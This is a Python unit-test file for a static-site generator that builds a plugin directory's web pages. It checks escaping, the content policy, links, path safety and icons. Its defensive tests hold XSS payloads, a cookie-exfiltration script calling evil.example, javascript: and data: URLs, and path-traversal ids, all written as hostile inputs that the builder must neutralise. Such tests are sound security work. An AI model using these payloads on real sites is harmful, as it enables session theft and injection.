import base64
import hashlib
import json
import os
import re
import unittest
from html.parser import HTMLParser

from fakes import ROOT, SHELLY, SHELLY_REPO, SVG_ICON, SVG_ICON_DARK, FakeGitHub, Store, icon_ref

import build_site
import store
import withdraw

EVIL = '<script>alert(1)</script><img src=x onerror=alert(2)>"\'&'


class Page(HTMLParser):
    """Everything a browser would act on in a page."""

    def __init__(self, text):
        super().__init__()
        self.tags, self.links, self.scripts, self.handlers, self.text = [], [], [], [], []
        self._in = None
        self.feed(text)

    def handle_starttag(self, tag, attrs):
        self.tags.append(tag)
        self._in = tag
        for k, v in attrs:
            if k in ("href", "src", "action"):
                self.links.append(v)
            if k.startswith("on") or k == "style":
                self.handlers.append((tag, k))

    def handle_endtag(self, tag):
        self._in = None

    def handle_data(self, data):
        if self._in == "script":
            self.scripts.append(data)
        else:
            self.text.append(data)


def built(test, index, status=None, icons=None):
    out = os.path.join(Store(test, with_fixtures=False).dir, "public")
    log = []
    names = build_site.build(index, status or {}, out, ROOT, log=log.append, icons=icons)
    pages = {}
    for folder, _, files in os.walk(out):
        for f in files:
            if folder == os.path.join(out, "icons"):
                continue
            path = os.path.join(folder, f)
            with open(path, encoding="utf-8") as fh:
                pages[os.path.relpath(path, out)] = fh.read()
    return out, names, pages, log


def listed_index(test):
    s, gh = Store(test), FakeGitHub().add_repo(SHELLY_REPO).add_repo("solarfan/hc-enphase", repo_id=2)
    gh.release_plugin(SHELLY_REPO, SHELLY, "0.1.0", min_core="0.3.26")
    gh.release_plugin(SHELLY_REPO, SHELLY, "0.1.1", asks={"devices": ["/dev/ttyUSB0"], "listen": [8765]})
    gh.release_plugin("solarfan/hc-enphase", "plugin.enphase", "1.0.3")
    _, status = s.run(gh)
    return s.index, status


class Site(unittest.TestCase):
    def test_the_pages(self):
        index, status = listed_index(self)
        _, names, pages, log = built(self, index, status)
        self.assertEqual(log, [])
        self.assertEqual(sorted(names), ["enphase", "shelly"])
        self.assertEqual(sorted(pages), [
            "index.html", "list-your-plugin/index.html", "plugin/enphase/index.html",
            "plugin/shelly/index.html", "rules/index.html", "status/index.html"])
        browse = pages["index.html"]
        for text in ("Plugins from the community", "Shelly Dimmer", "by dana · Lighting", "Open source", "Closed source",
                     "Search 2 plugins", "Open source only", "Use this site in homeCore", 'href="plugin/shelly/index.html"'):
            self.assertIn(text, browse)
        one = pages["plugin/shelly/index.html"]
        sha = store.plugin_entry(index, SHELLY)["versions"][0]["artifacts"][0]["sha256"]
        for text in ("Listed by its author, not reviewed, tested or vouched for by homeCore.", "needs homeCore 0.3.26", sha, "github.com/dana/hc-shelly",
                     "MIT", "plugin.shelly", "Dec 30, 2026", "/dev/ttyUSB0", "Listens on port 8765", "Report this plugin",
                     "https://github.com/homeCore-io/community-plugins/issues/new?template=report.yml&amp;title=Report%3A+plugin.shelly&amp;plugin=plugin.shelly"):
            self.assertIn(text, one)
        self.assertIn("Nothing beyond the network", pages["plugin/enphase/index.html"])
        self.assertIn("mailto:support@solarfan.example", pages["plugin/enphase/index.html"])
        listing = pages["list-your-plugin/index.html"]
        for text in ("Build it", "Release it on GitHub", "Register once", "Keep releasing", "plugins/shelly.toml",
                     "homecore-plugin.json", "community-plugin-release.yml"):
            self.assertIn(text, listing)
        for text in ("No passing off", "Withdrawal", "Closed source is allowed", "A repo that changes hands", "No review, no warranty"):
            self.assertIn(text, pages["rules/index.html"])
        self.assertIn('id="how-this-site-works"', pages["rules/index.html"])

    def test_a_version_says_which_plugin_runtime_it_runs_on_and_a_refusal_ends(self):
        node = {"version": "0.2.0", "artifacts": [
            {"os": "linux", "arch": "x86_64", "runtime": "node", "abi": "node24-glibc_2_28", "url": "", "sha256": "0" * 64}]}
        python = {"version": "1.0.0", "artifacts": [
            {"os": "linux", "arch": "x86_64", "runtime": "python", "abi": "cp313-manylinux_2_28", "url": "", "sha256": "0" * 64}]}
        self.assertIn("runs on a Node.js plugin runtime", build_site.version_row(node))
        self.assertIn("runs on a Python plugin runtime", build_site.version_row(python))
        native = {"version": "0.1.0", "artifacts": [{"os": "linux", "arch": "x86_64", "url": "", "sha256": "0" * 64}]}
        self.assertNotIn("plugin runtime", build_site.version_row(native))
        page = build_site.status_page({"plugins": {"plugin.shelly": {"state": "refused", "problems": [
            {"code": "abi", "what": "dana/hc-shelly v0.2.0", "why": "abi is 'glibc'", "fix": "Set \"abi\" as the shared workflow does"}]}}})
        self.assertIn("abi is &#x27;glibc&#x27;. Set &quot;abi&quot; as the shared workflow does.</li>", page)

    def test_every_page_fits_a_phone_and_runs_only_our_script(self):
        index, status = listed_index(self)
        _, _, pages, _ = built(self, index, status)
        js_hash = "'sha256-" + base64.b64encode(hashlib.sha256(build_site.JS.encode()).digest()).decode() + "'"
        for name, text in pages.items():
            with self.subTest(name):
                self.assertIn('<meta name="viewport" content="width=device-width,initial-scale=1">', text)
                self.assertIn("Content-Security-Policy", text)
                self.assertIn(js_hash.replace("'", "&#x27;"), text)
                page = Page(text)
                self.assertEqual(page.handlers, [], "no inline handlers or styles: the policy would block them")
                self.assertEqual(page.scripts, [build_site.JS] if name == "index.html" else [])
                self.assertNotIn(" — ", "".join(page.text))
                for link in page.links:
                    self.assertTrue(link.startswith(("https://", "mailto:", "../", "index.html", "plugin/", "rules/", "list-your-plugin/")), link)

    def test_values_from_authors_are_escaped_everywhere(self):
        index, status = listed_index(self)
        entry = store.plugin_entry(index, SHELLY)
        entry.update(name=EVIL, description=EVIL, category=EVIL, license=EVIL, contact=EVIL, listed=EVIL, source=EVIL)
        v = entry["versions"][0]
        v.update(version=EVIL, min_core=EVIL, published=EVIL)
        v["asks"] = {"devices": [EVIL], "listen": [8080]}
        v["artifacts"][0].update(sha256=EVIL, url="https://github.com/dana/hc-shelly/releases/download/v1/" + EVIL, arch=EVIL)
        withdraw.withdraw(index, SHELLY, "0.1.1", EVIL, "2027-01-03")
        status["plugins"][SHELLY].update(repo=EVIL, versions=[EVIL],
                                         problems=[{"what": EVIL, "why": EVIL, "fix": EVIL}])
        _, _, pages, _ = built(self, index, status)
        for name, text in pages.items():
            with self.subTest(name):
                page = Page(text)
                self.assertNotIn("img", page.tags)
                self.assertEqual(page.tags.count("script"), 1 if name == "index.html" else 0)
                self.assertEqual(page.handlers, [])
                self.assertNotIn("<script>alert", text)
                self.assertNotIn("onerror=alert(2)>", text.replace("&gt;", "").replace("onerror=alert(2)&gt;", ""))
        self.assertIn("&lt;script&gt;alert(1)&lt;/script&gt;", pages["plugin/shelly/index.html"])
        self.assertIn("&lt;script&gt;alert(1)&lt;/script&gt;", pages["index.html"])
        self.assertIn("&lt;script&gt;alert(1)&lt;/script&gt;", pages["status/index.html"])

    def test_a_description_with_a_script_in_it_from_a_real_registration(self):
        s, gh = Store(self), FakeGitHub().add_repo(SHELLY_REPO).add_repo("solarfan/hc-enphase", repo_id=2)
        s.write("shelly.toml", s.read("shelly.toml").replace(
            "Shelly Dimmer Gen3 on your network, with changes made at the wall.",
            "<script>fetch('//evil.example/'+document.cookie)</script>"))
        gh.release_plugin(SHELLY_REPO, SHELLY, "0.1.0")
        s.run(gh)
        _, _, pages, _ = built(self, s.index)
        for name in ("index.html", "plugin/shelly/index.html"):
            self.assertNotIn("<script>fetch", pages[name])
            self.assertIn("&lt;script&gt;fetch(&#x27;//evil.example/&#x27;+document.cookie)&lt;/script&gt;", pages[name])
            self.assertEqual(Page(pages[name]).tags.count("script"), 1 if name == "index.html" else 0)

    def test_links_only_go_where_they_may(self):
        index, _ = listed_index(self)
        entry = store.plugin_entry(index, SHELLY)
        for contact in ("javascript:alert(1)", "data:text/html,<script>alert(1)</script>", "http://insecure.example/",
                        "https://ok.example/\" onmouseover=\"alert(1)", "//evil.example"):
            with self.subTest(contact):
                entry["contact"] = contact
                entry["repo"] = "dana/hc-shelly\"><script>"
                _, _, pages, _ = built(self, index)
                page = Page(pages["plugin/shelly/index.html"])
                self.assertEqual(page.handlers, [])
                self.assertNotIn("script", page.tags)
                for link in page.links:
                    self.assertTrue(link.startswith(("../../", "https://homecore.io", "https://fonts.googleapis.com/",
                                                     "https://github.com/homeCore-io/community-plugins/issues/new?")), link)

    def test_a_name_that_would_leave_the_folder_gets_no_page(self):
        for bad in ("plugin.../../../../escaped", "plugin./etc/passwd", "plugin.a/b", "../x", "plugin.", "plugin.UPPER",
                    "plugin.x\x00y", 7, None):
            with self.subTest(bad):
                index, _ = listed_index(self)
                index["plugins"].append({"id": bad, "name": "Escaped", "description": "x", "versions": []})
                out, names, pages, log = built(self, index)
                self.assertEqual(sorted(names), ["enphase", "shelly"])
                self.assertEqual(len(log), 1)
                self.assertIn("skipped", log[0])
                self.assertNotIn("Escaped", pages["index.html"])
                top = os.path.dirname(out)
                found = [os.path.join(d, f) for d, _, fs in os.walk(top) for f in fs]
                self.assertTrue(all(os.path.realpath(f).startswith(os.path.realpath(out) + os.sep) or "/plugins/" in f for f in found))
                self.assertEqual(sorted(os.listdir(os.path.join(out, "plugin"))), ["enphase", "shelly"])

    def test_a_plugin_shows_its_icon_and_one_without_shows_its_initial(self):
        s, gh = Store(self), FakeGitHub().add_repo(SHELLY_REPO).add_repo("solarfan/hc-enphase", repo_id=2)
        gh.release_plugin(SHELLY_REPO, SHELLY, "0.1.0", files={"icon.svg": SVG_ICON, "dark.svg": SVG_ICON_DARK},
                          icon=icon_ref("icon.svg", SVG_ICON), icon_dark=icon_ref("dark.svg", SVG_ICON_DARK))
        gh.release_plugin("solarfan/hc-enphase", "plugin.enphase", "1.0.3")
        s.run(gh)
        out, _, pages, log = built(self, s.index, icons=s.icons)
        self.assertEqual(log, [])
        for name, root in (("index.html", ""), ("plugin/shelly/index.html", "../../")):
            with self.subTest(name):
                page = Page(pages[name])
                self.assertEqual(page.tags.count("img"), 1)
                self.assertEqual(page.tags.count("svg"), 0, "an icon is a picture file, never markup in the page")
                self.assertIn(f'<picture><source srcset="{root}icons/plugin.shelly-dark.svg" media="(prefers-color-scheme: dark)">'
                              f'<img src="{root}icons/plugin.shelly.svg" alt=""', pages[name])
                self.assertEqual(page.handlers, [])
                self.assertEqual(os.path.normpath(os.path.join(os.path.dirname(name), root)), ".")
        self.assertIn("img-src &#x27;self&#x27;", pages["index.html"], "the policy lets the page's own pictures load")
        # The plugin without one keeps the tile with its initial.
        self.assertIn('<div class="kind" aria-hidden="true">E</div>', pages["index.html"])
        self.assertIn('<div class="kind big" aria-hidden="true">E</div>', pages["plugin/enphase/index.html"])
        self.assertNotIn("<img", pages["plugin/enphase/index.html"])
        # Built somewhere else, the icons come along.
        for name, data in (("plugin.shelly.svg", SVG_ICON), ("plugin.shelly-dark.svg", SVG_ICON_DARK)):
            with open(os.path.join(out, "icons", name), "rb") as f:
                self.assertEqual(f.read(), data)
        # No dark icon: a plain img.
        entry = store.plugin_entry(s.index, SHELLY)
        del entry["icon_dark"]
        _, _, pages, _ = built(self, s.index, icons=s.icons)
        self.assertNotIn("<picture", pages["index.html"])
        self.assertIn('<div class="kind icon" aria-hidden="true"><img src="icons/plugin.shelly.svg" alt=""', pages["index.html"])

    def test_an_icon_path_the_store_did_not_write_is_not_shown(self):
        index, _ = listed_index(self)
        entry = store.plugin_entry(index, SHELLY)
        good = {"path": "icons/plugin.shelly.svg", "sha256": "0" * 64, "size": 10, "type": "image/svg+xml"}
        for bad in ({"path": "https://evil.example/x.svg"}, {"path": "../../x.svg"}, {"path": "icons/plugin.enphase.svg"},
                    {"path": "icons/plugin.shelly.png"}, {"path": 'icons/x.svg" onerror="alert(1)'}, {"type": "text/html"}):
            with self.subTest(bad):
                entry["icon"] = good | bad
                entry["icon_dark"] = good | bad
                _, _, pages, _ = built(self, index)
                for name in ("index.html", "plugin/shelly/index.html"):
                    page = Page(pages[name])
                    self.assertNotIn("img", page.tags)
                    self.assertNotIn("source", page.tags)
                    self.assertEqual(page.handlers, [])
        entry["icon"] = "icons/plugin.shelly.svg"
        _, _, pages, _ = built(self, index)
        self.assertNotIn("<img", pages["index.html"])

    def test_withdrawn_shows_with_its_reason(self):
        index, _ = listed_index(self)
        withdraw.withdraw(index, SHELLY, "0.1.1", "It bricks dimmers on firmware 1.4.", "2027-01-03")
        withdraw.withdraw(index, "plugin.enphase", None, "The author asked for it to be taken down.", "2027-01-04")
        _, _, pages, _ = built(self, index)
        one = pages["plugin/shelly/index.html"]
        self.assertIn("Withdrawn Jan 3, 2027.", one)
        self.assertIn("It bricks dimmers on firmware 1.4.", one)
        gone = pages["plugin/enphase/index.html"]
        self.assertIn("Withdrawn Jan 4, 2027.", gone)
        self.assertIn("The author asked for it to be taken down.", gone)
        card = re.search(r'<li [^>]*>(?:(?!</li>).)*Enphase(?:(?!</li>).)*</li>', pages["index.html"]).group(0)
        self.assertIn("Withdrawn", card)
        card = re.search(r'<li [^>]*>(?:(?!</li>).)*Shelly Dimmer(?:(?!</li>).)*</li>', pages["index.html"]).group(0)
        self.assertNotIn("Withdrawn", card)
        self.assertIn(">0.1.0", card)

    def test_an_empty_store_and_stale_pages(self):
        out, names, pages, _ = built(self, store.empty_index())
        self.assertEqual(names, [])
        self.assertIn("Nothing is listed yet.", pages["index.html"])
        index, _ = listed_index(self)
        build_site.build(index, {}, out, ROOT)
        index["plugins"] = [p for p in index["plugins"] if p["id"] == SHELLY]
        build_site.build(index, {}, out, ROOT)
        self.assertEqual(os.listdir(os.path.join(out, "plugin")), ["shelly"])

    def test_the_committed_public_folder(self):
        with open(os.path.join(ROOT, "public", "CNAME"), encoding="utf-8") as f:
            self.assertEqual(f.read(), "plugins.homecore.io\n")
        with open(os.path.join(ROOT, "public", "index.json"), encoding="utf-8") as f:
            index = json.load(f)
        self.assertEqual(index["schema"], "1")
        self.assertEqual(index["source"]["key_id"], "community-1")


if __name__ == "__main__":
    unittest.main()
